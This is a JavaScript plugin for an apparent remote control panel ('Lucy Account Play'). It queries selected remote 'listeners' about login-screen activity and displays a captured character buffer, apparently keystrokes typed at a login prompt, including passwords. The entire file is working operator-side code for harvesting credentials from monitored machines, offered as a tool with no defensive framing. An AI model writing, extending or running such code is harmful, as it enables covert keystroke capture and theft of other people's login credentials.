/* Lucy Account Play: DOM-side login activity status.
 * Shows login activity + reveals the stored character buffer (lucyslaptazdom).
 */
(() => {
  "use strict";

  const ROOT = window;
  if (!ROOT.LucyControlPanel) {
    console.error("[Lucy Account Play] Control panel is not loaded.");
    return;
  }

  ROOT.LucyControlPanel.registerControl({
    id: "account-play",
    title: "Account Play",
    description: "View login activity reported by the selected listener.",
    keywords: ["account", "login", "activity", "password"],

    mount(context, workspace) {
      const make = (tag, cls, value) => {
        const node = document.createElement(tag);
        if (cls) node.className = cls;
        if (value !== undefined) node.textContent = String(value);
        return node;
      };

      let selectedId = null;
      let latestChars = [];          // holds the last lucyslaptazdom we received

      // UI elements
      const target = make(
        "div",
        "lucy-control-target",
        "No listener selected."
      );

      const activity = make(
        "div",
        "lucy-control-multiplier",
        "Login activity: not checked"
      );

      const status = make(
        "p",
        "lucy-control-state",
        "Waiting for listener status."
      );

      const revealBtn = make("button", "lucy-control-button", "Reveal stored characters");
      revealBtn.type = "button";
      revealBtn.disabled = true;

      const revealed = make(
        "pre",
        "lucy-control-revealed",
        "(nothing revealed yet)"
      );
      revealed.style.whiteSpace = "pre-wrap";
      revealed.style.wordBreak = "break-all";
      revealed.style.marginTop = "8px";
      revealed.style.padding = "8px";
      revealed.style.background = "rgba(0,0,0,0.25)";
      revealed.style.borderRadius = "6px";
      revealed.style.fontSize = "13px";

      const note = make(
        "p",
        "lucy-control-note",
        "Click Reveal to show the characters currently stored in lucyslaptazdom on the selected listener."
      );

      workspace.append(target, activity, status, revealBtn, revealed, note);

      // ---------- helpers ----------
      function setRevealedText(chars) {
        if (!Array.isArray(chars) || chars.length === 0) {
          revealed.textContent = "(empty)";
          return;
        }
        // Show both the raw array and a joined string for readability
        revealed.textContent =
          "Array (" + chars.length + "): " + JSON.stringify(chars) +
          "\n\nJoined: " + chars.join("");
      }

      function queryStatus(peer) {
        selectedId = peer?.id || null;
        latestChars = [];
        revealBtn.disabled = true;
        setRevealedText([]);

        target.textContent = peer
          ? "Target listener: " + (peer.label || peer.id) + " · ID " + peer.id
          : "No listener selected. Select one on Dashboard.";

        if (!peer || !peer.online) {
          activity.textContent = "Login activity: unavailable";
          status.textContent = peer
            ? "Selected listener is offline."
            : "Choose a listener to check login activity.";
          return;
        }

        activity.textContent = "Login activity: checking…";
        status.textContent = "Requesting status from listener…";

        try {
          context.sendCommand("accountplay.status", {}, peer.id);
        } catch (error) {
          status.textContent =
            "Could not request status: " + (error.message || error);
        }
      }

      // ---------- events ----------
      revealBtn.addEventListener("click", () => {
        setRevealedText(latestChars);
      });

      const offSelection = context.onSelectionChange(queryStatus);

      const offResponse = context.onResponse(message => {
        if (
          message.command !== "accountplay.status" ||
          String(message.from) !== String(selectedId)
        ) {
          return;
        }

        if (message.status !== "ok" || !message.result) {
          activity.textContent = "Login activity: unavailable";
          status.textContent =
            message.error?.message || message.status || "Request failed.";
          latestChars = [];
          revealBtn.disabled = true;
          return;
        }

        const result = message.result;

        activity.textContent = result.inputActivity
          ? "Login activity: observed"
          : "Login activity: not observed";

        status.textContent = result.loginScreenSeen
          ? "The listener has seen the login screen."
          : "The listener has not seen the login screen yet.";

        // Store the characters so the Reveal button can show them
        latestChars = Array.isArray(result.lucyslaptazdom)
          ? result.lucyslaptazdom
          : [];

        revealBtn.disabled = false;
      });

      // Initial load
      queryStatus(context.getSelectedParticipant());

      return () => {
        offSelection?.();
        offResponse?.();
      };
    }
  });

  console.info("[Lucy Account Play] DOM control registered.");
})();
